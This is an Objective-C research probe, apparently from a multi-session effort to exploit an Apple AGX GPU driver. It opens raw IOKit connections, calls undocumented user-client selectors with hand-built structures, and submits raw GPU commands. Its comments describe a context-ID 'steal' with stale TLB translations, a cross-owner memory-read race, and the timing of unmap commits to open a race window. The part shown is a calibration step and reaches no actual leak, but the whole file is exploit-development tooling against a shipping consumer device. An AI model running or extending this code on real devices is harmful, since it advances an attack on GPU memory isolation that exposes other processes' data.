// signal_steal — Path B decisive experiment using a PROVEN-CLEAN GPU command.
//
// Why this probe exists:
//   Session 15 proved (offline, byte-level) that the steal path
//   ep11 REMOVE_CTX_ID -> ep10 SET_CTX_ID issues ZERO GMMU TLB invalidation.
//   The remaining gap was "we need a GPU access that actually EXECUTES on a raw
//   connection". Metal AGXCL replay is dead (private rid tables). BUT Session 8/9
//   already proved a hand-built type 1 SignalEvent DOES execute on a raw connection
//   (MTLSharedEvent.signaledValue reached 42/777/888). That command touches no
//   Metal rid at all — it is the clean executable primitive we needed.
//
// Design:
//   Each of 64 raw connections submits ONE SignalEvent (clean, no fault expected).
//   Each connection owns its own MTLSharedEvent, so success is directly observable
//   from userspace via signaledValue — no syslog, no KRW, no GPU fault needed.
//
//   Two phases:
//     P1 (control): 1 connection, SignalEvent -> expect signaled + recoveryCount delta 0.
//     P2 (steal)  : 63 connections each SignalEvent (clean occupancy, refcount drops
//                   on completion instead of via GPU restart), then the 64th (thief)
//                   SignalEvent. Compare:
//                     - does the 64th still signal?  (steal happened, still functional)
//                     - recoveryCount delta         (clean vs fault occupancy)
//                     - victim's event still usable afterwards?
//
//   This replaces O1's 63 GPU restarts with 63 CLEAN completions, which preserves
//   GMMU/TLB state — exactly what the stale-translation hypothesis needs.
//
// Hard constraints: pure userspace, no KRW, never resubmit a victim GART,
// background queue + _exit(0), device stays 24A437.

#import <Metal/Metal.h>
#import <IOKit/IOKitLib.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <stdarg.h>
#include <mach/mach.h>
#include <time.h>

static double nowUs(void){ struct timespec ts; clock_gettime(CLOCK_MONOTONIC,&ts); return ts.tv_sec*1e6+ts.tv_nsec/1e3; }

static FILE* lf = NULL;
static void logline(const char* fmt, ...) {
    char buf[2048]; va_list ap; va_start(ap, fmt); vsnprintf(buf, sizeof(buf), fmt, ap); va_end(ap);
    fprintf(stderr, "%s", buf);
    if (lf) { fprintf(lf, "%s", buf); fflush(lf); }
}

// Userspace GPU-restart oracle (works over network pairing, unlike idevicesyslog).
static uint64_t readRecoveryCount(void) {
    io_service_t acc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAcceleratorG18P"));
    if (!acc) return UINT64_MAX;
    uint64_t val = UINT64_MAX;
    CFTypeRef v = IORegistryEntryCreateCFProperty(acc, CFSTR("PerformanceStatistics"), kCFAllocatorDefault, 0);
    if (v) {
        NSDictionary* d = (__bridge_transfer NSDictionary*)v;
        NSNumber* n = d[@"recoveryCount"];
        if (n) val = n.unsignedLongLongValue;
    }
    IOObjectRelease(acc);
    return val;
}

struct RawConn {
    io_connect_t c;
    uint64_t qid;
    uint32_t ridA, ridB;
    uint64_t vaA, vaB;
};

static int openRaw(io_service_t svc, RawConn* rc) {
    memset(rc, 0, sizeof(*rc));
    if (IOServiceOpen(svc, mach_task_self(), 1, &rc->c) != KERN_SUCCESS) return -1;
    uint8_t qIn[0x410] = {0}, qOut[16] = {0}; size_t qOutSz = 16;
    IOConnectCallMethod(rc->c, 6, NULL, 0, qIn, 0x410, NULL, NULL, qOut, &qOutSz);
    rc->qid = *(uint64_t*)qOut;
    uint64_t nsIn[2] = {0x100, 0x28}; uint8_t nOut[16] = {0}; size_t nOutSz = 16;
    IOConnectCallMethod(rc->c, 14, nsIn, 2, NULL, 0, NULL, NULL, nOut, &nOutSz);
    uint64_t nqId = *(uint32_t*)(nOut + 8);
    uint64_t bIn[2] = {rc->qid, nqId};
    IOConnectCallMethod(rc->c, 24, bIn, 2, NULL, 0, NULL, NULL, NULL, NULL);
    uint64_t in2[2] = {1, 0x10000}; uint8_t oA[16] = {0}, oB[16] = {0}; size_t sA = 16, sB = 16;
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oA, &sA);
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oB, &sB);
    rc->vaA = *(uint64_t*)oA; rc->ridA = *(uint32_t*)(oA + 12);
    rc->vaB = *(uint64_t*)oB; rc->ridB = *(uint32_t*)(oB + 12);
    return 0;
}

// PROVEN recipe (Session 8/9): type 1 segment directory + 24-byte SignalEvent.
//   shA: {u32 op=3, u32 size=0x18, u32 eventPort, pad, u64 value}
//   shB: {+8 count=1, +0xc ctrl=0xc0000001, +0x10 start=0, +0x14 end=0x18}
static uint64_t submitSignal(RawConn* rc, uint32_t evPort, uint64_t value) {
    memset((void*)rc->vaA, 0, 0x1000);
    memset((void*)rc->vaB, 0, 0x1000);
    uint8_t* a = (uint8_t*)rc->vaA;
    *(uint32_t*)(a + 0)  = 3;
    *(uint32_t*)(a + 4)  = 0x18;
    *(uint32_t*)(a + 8)  = evPort;
    *(uint64_t*)(a + 16) = value;
    uint8_t* b = (uint8_t*)rc->vaB;
    *(uint32_t*)(b + 8)    = 1;
    *(uint32_t*)(b + 12)   = 0xc0000001;
    *(uint32_t*)(b + 0x10) = 0;
    *(uint32_t*)(b + 0x14) = 0x18;
    uint8_t rec[0x40] = {0};
    *(uint32_t*)rec = rc->ridA; *(uint32_t*)(rec + 4) = rc->ridB;
    uint64_t si[4] = {rc->qid, 0, 1, 0x40}; uint64_t so[1] = {0}; uint32_t soc = 1;
    IOConnectCallMethod(rc->c, 25, si, 4, rec, 0x40, so, &soc, NULL, NULL);
    return so[0];
}


// First-principles reframe (Session 19):
//   Occupancy comes from DESCRIPTOR/QUEUE creation + pool_alloc.
//   Cleanliness comes from the COMMAND CONTENT being valid.
//   These are ORTHOGONAL. The A15 event-wait command was only a CARRIER whose
//   virtue was "completion controlled from userspace" — not the number 65540.
//
//   Offline evidence on G18P: the pool_alloc caller 0x84cc1f8 takes its type
//   argument from obj+0x984 (a QUEUE-TYPE index used to index device+0x11790),
//   and obj has +0xb88/+0xc10/+0xc5c fields => obj is a COMMAND QUEUE, not a
//   per-command descriptor. The gate obj+0x1d9 is a capability bit copied at
//   queue creation from another object's +0x25d. It writes the ctx to obj+0x154.
//   AGXBlockFence (0x84eabd8 / 0x84ead00) READS +0x154 but never allocates it.
//
//   => Session 16's "SignalEvent does not occupy a slot" was measured on the
//      WRONG function (the fence prepare). The slot is a QUEUE-level resource
//      allocated on the submit path, independent of command content.
//
//   Therefore: N queues, each submitting ONE proven-clean SignalEvent, should
//   occupy N slots with zero GPU restarts. No wait command needed at all.
//
// Test:
//   A) 1 queue, 1 SignalEvent  -> baseline (clean, and does it allocate?)
//   B) N queues on ONE connection, each 1 SignalEvent -> queue-level occupancy
//   C) N connections x 1 queue each, 1 SignalEvent    -> connection-level
//   Verdict signals: recoveryCount delta (must be 0), signaledValue (must
//   advance), and submit latency (first-submit-on-a-fresh-queue should be
//   measurably slower if it allocates a ctx; later ones fast).


// RESIDENT_RACE — Session 20.
//
// First-principles decision (no user choice needed): occupancy is a MEANS,
// the cross-owner race is the GOAL. Two known contaminants must be removed
// before any negative result can be trusted:
//
//   (1) RESIDENCY EVICTION (learned from public work, and CONFIRMED absent from
//       our own code): every probe so far never calls sel 11 at all, and the
//       raw-GVA compute reader bypasses Metal residency tracking. AGX's
//       background evictor unmaps idle fixed-GVA resources within seconds, so
//       GPU reads return 0 while CPU backing is intact. That masquerades as
//       "cross-owner access failed" => our PHYS_JUDGE hits=0/64 may be a FALSE
//       NEGATIVE. Fix: hold residency through a REAL Metal resource + real
//       Metal commits, and re-verify the baseline before every round.
//
//   (2) GPU FAULT CONTAMINATION: Metal AGXCL block replay faults every time
//       (Session 16 oracle, delta=1), destroying GMMU/TLB state. Fix: apply
//       pressure with the PROVEN-CLEAN bulk primitive from Session 19
//       (N queues x SignalEvent, 512/512 clean, zero restarts).
//
// Design: use ordinary Metal buffers (not raw fixed GVA) so residency is
// tracked by Metal itself. A victim buffer holds a canary. Many external
// connections apply clean queue pressure. Between rounds we run a real Metal
// compute pass that reads the victim buffer, and we ALWAYS first re-verify a
// control read of our own buffer. Only rounds with a verified-good baseline
// count. We report cross-owner hits AND baseline validity separately, so a
// zero-hit result can be distinguished from an evicted/invalid measurement.

static id<MTLDevice> gDev;
static id<MTLCommandQueue> gMQ;
static id<MTLComputePipelineState> gPSO;

static int setupMetal(void) {
    gDev = MTLCreateSystemDefaultDevice();
    if (!gDev) return -1;
    gMQ = [gDev newCommandQueue];
    if (!gMQ) return -1;
    // kernel: out[i] = in[i]  (plain copy, so a cross-owner hit shows up as
    // someone else's canary instead of ours)
    NSString* src = @"#include <metal_stdlib>\nusing namespace metal;\n"
                     "kernel void cp(device const uint* in [[buffer(0)]],\n"
                     "               device uint* out [[buffer(1)]],\n"
                     "               uint gid [[thread_position_in_grid]]) {\n"
                     "  out[gid] = in[gid];\n}\n";
    NSError* err = nil;
    id<MTLLibrary> lib = [gDev newLibraryWithSource:src options:nil error:&err];
    if (!lib) { logline("Metal lib err=%s\n", err.description.UTF8String); return -1; }
    id<MTLFunction> fn = [lib newFunctionWithName:@"cp"];
    if (!fn) return -1;
    gPSO = [gDev newComputePipelineStateWithFunction:fn error:&err];
    if (!gPSO) { logline("PSO err=%s\n", err.description.UTF8String); return -1; }
    return 0;
}

// Real Metal compute copy: reads src buffer into dst buffer. Metal tracks
// residency for both, so no eviction ambiguity.
static int metalCopy(id<MTLBuffer> srcB, id<MTLBuffer> dstB, NSUInteger n) {
    id<MTLCommandBuffer> cb = [gMQ commandBuffer];
    if (!cb) return -1;
    id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
    if (!en) return -1;
    [en setComputePipelineState:gPSO];
    [en setBuffer:srcB offset:0 atIndex:0];
    [en setBuffer:dstB offset:0 atIndex:1];
    NSUInteger tg = MIN((NSUInteger)64, n);
    [en dispatchThreads:MTLSizeMake(n,1,1) threadsPerThreadgroup:MTLSizeMake(tg,1,1)];
    [en endEncoding];
    [cb commit];
    [cb waitUntilCompleted];
    return (cb.status == MTLCommandBufferStatusCompleted) ? 0 : -1;
}


// UNMAP_ALIGN — Session 20 step 2.
//
// Session 16 established sel 9 returns in ~0.07ms because unmap is QUEUED and
// committed later (AGXUAT::queueUnmap -> commitUnmaps). So a concurrency window
// aligned to the sel 9 RETURN is aligned to the wrong event.
//
// Public work supplies the missing lever: a single sel 11 {rid, 5}
// (make-resident) can force the unified commitUnmaps to fire. Also sel 11 is
// set_resource_purgeable: modes 1..4 do NOT tear down the GVA, only mode 5 is
// make-resident.
//
// This probe first CALIBRATES those ABI facts on T8150 (we have never called
// sel 11 at all in any prior probe), then measures whether the unmap commit is
// observable as a latency step, which is what a real race window needs.
//
// All resources here are ordinary Metal buffers plus one raw sel 8 resource, so
// we can compare tracked vs untracked residency directly.

static void run(void) {
    NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    lf=fopen([[docs stringByAppendingPathComponent:@"unmap_align.log"] UTF8String],"w");
    logline("UNMAP_ALIGN begin — calibrate sel 11 modes and locate the commit point\n");
    if (setupMetal()!=0){logline("Metal setup fail\n");fclose(lf);_exit(1);}
    io_service_t svc=IOServiceGetMatchingService(kIOMainPortDefault,IOServiceMatching("AGXAcceleratorG18P"));
    if(!svc){logline("no svc\n");fclose(lf);_exit(1);}
    uint64_t r0=readRecoveryCount();
    RawConn rc;
    if(openRaw(svc,&rc)!=0){logline("openRaw fail\n");fclose(lf);_exit(1);}
    logline("conn qid=%llu ridA=%u ridB=%u rec=%llu\n",
            (unsigned long long)rc.qid,rc.ridA,rc.ridB,(unsigned long long)r0);

    // Create a raw resource via sel 8 (0x68 form, as used by all prior probes).
    uint8_t rIn[0x68]={0};
    const uint8_t baseBytes[]={0x00,0,0,0,0,0,0,0, 1,0,1,0,1,0,0,0, 1,1,0,1,0x30,0x04};
    memcpy(rIn,baseBytes,sizeof(baseBytes));
    uint64_t sz=0x100000;
    *(uint64_t*)(rIn+0x38)=sz; *(uint64_t*)(rIn+0x40)=sz; *(uint64_t*)(rIn+0x48)=sz;
    uint8_t rOut[0x200]={0}; size_t rOutSz=0x200;
    kern_return_t kr8=IOConnectCallMethod(rc.c,8,NULL,0,rIn,0x68,NULL,NULL,rOut,&rOutSz);
    uint64_t gva=*(uint64_t*)rOut, cpu=*(uint64_t*)(rOut+8);
    uint32_t rid=*(uint32_t*)(rOut+0x24);
    logline("sel8 kr=%#x gva=%#llx cpu=%#llx rid=%u\n",kr8,
            (unsigned long long)gva,(unsigned long long)cpu,rid);
    if(kr8!=KERN_SUCCESS||!rid){logline("sel8 failed, abort\n");fclose(lf);_exit(1);}
    // write a marker via the CPU alias if it is writable
    if(cpu){
        uint32_t* p=(uint32_t*)cpu;
        p[0]=0xC1C1C1C1u; p[1]=0xC2C2C2C2u;
        logline("CPU alias wrote marker %08x %08x\n",p[0],p[1]);
    }

    // ---- Calibrate sel 11 modes 1..5 (never called before in this project) ----
    for(uint64_t mode=1;mode<=5;mode++){
        uint64_t si[2]={rid,mode};
        double t0=nowUs();
        kern_return_t kr=IOConnectCallMethod(rc.c,11,si,2,NULL,0,NULL,NULL,NULL,NULL);
        double el=nowUs()-t0;
        uint32_t v0=cpu?((uint32_t*)cpu)[0]:0;
        logline("sel11 {rid,%llu} kr=%#x lat=%.1fus cpuMarker=%08x\n",
                (unsigned long long)mode,kr,el,v0);
        usleep(5000);
    }

    // ---- Measure sel 9 (queued unmap) latency, then sel 11 mode 5 as the
    //      candidate commit trigger. Repeat to see if mode 5 shows a latency
    //      step consistent with forcing commitUnmaps. ----
    const int REP=12;
    double lat9[REP], lat5[REP];
    for(int i=0;i<REP;i++){
        // re-make-resident first so each round starts mapped
        uint64_t si5[2]={rid,5};
        IOConnectCallMethod(rc.c,11,si5,2,NULL,0,NULL,NULL,NULL,NULL);
        usleep(2000);
        uint64_t si9[2]={rid,0};
        double t0=nowUs();
        kern_return_t kr9=IOConnectCallMethod(rc.c,9,si9,1,NULL,0,NULL,NULL,NULL,NULL);
        lat9[i]=nowUs()-t0;
        // immediately ask for make-resident: does it block on the pending unmap?
        double t1=nowUs();
        kern_return_t kr5=IOConnectCallMethod(rc.c,11,si5,2,NULL,0,NULL,NULL,NULL,NULL);
        lat5[i]=nowUs()-t1;
        if(i<3) logline("round%d sel9 kr=%#x lat=%.1fus | sel11{5} kr=%#x lat=%.1fus\n",
                        i,kr9,lat9[i],kr5,lat5[i]);
        usleep(3000);
    }
    double m9=1e18,M9=0,s9=0,m5=1e18,M5=0,s5=0;
    for(int i=0;i<REP;i++){ if(lat9[i]<m9)m9=lat9[i]; if(lat9[i]>M9)M9=lat9[i]; s9+=lat9[i];
                           if(lat5[i]<m5)m5=lat5[i]; if(lat5[i]>M5)M5=lat5[i]; s5+=lat5[i]; }
    logline("sel9  latency: min=%.1f max=%.1f avg=%.1fus\n",m9,M9,s9/REP);
    logline("sel11{5} latency: min=%.1f max=%.1f avg=%.1fus\n",m5,M5,s5/REP);

    uint64_t r1=readRecoveryCount();
    logline("FINAL recovery=%llu delta=%lld\n",(unsigned long long)r1,(long long)(r1-r0));
    logline("UNMAP_ALIGN done\n");
    fclose(lf);_exit(0);
}
int main(void){@autoreleasepool{dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED,0),^{run();});dispatch_main();}return 0;}
